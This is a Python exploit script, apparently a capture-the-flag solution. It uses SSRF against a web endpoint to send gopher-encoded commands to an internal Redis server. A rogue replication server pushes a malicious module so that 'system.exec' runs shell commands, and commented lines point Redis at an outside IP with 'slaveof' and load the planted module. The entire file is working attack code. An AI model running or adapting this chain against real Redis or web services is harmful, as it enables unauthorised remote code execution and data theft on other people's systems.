import threading
import time
import requests
from gopher_encode import gopher_encode
from rogue_server import RogueServer

def run_in_redis(cmd):
    url = "http://127.0.0.1:16251"

    host = "127.0.0.1" # target
    port = "6379"

    res = gopher_encode(host, port, cmd)

    params = {
        "a_param_you_never_guess" : "whatever",
        "url" : res
    }

    resp = requests.get(url=url, params=params)
    print(resp.text)


cmds = [
    # """slaveof 124.156.112.133 21000\r\nquit""", 
    # """module load ./dump.rdb\r\nquit""",
    """system.exec env\r\nquit"""
]

lport = "7777"
payload = open("module.so", "rb").read()

rogue_server = RogueServer(
    int(lport), 
    payload
)
threading.Thread(target=rogue_server.start)

for cmd in cmds:
    run_in_redis(cmd)
    time.sleep(5)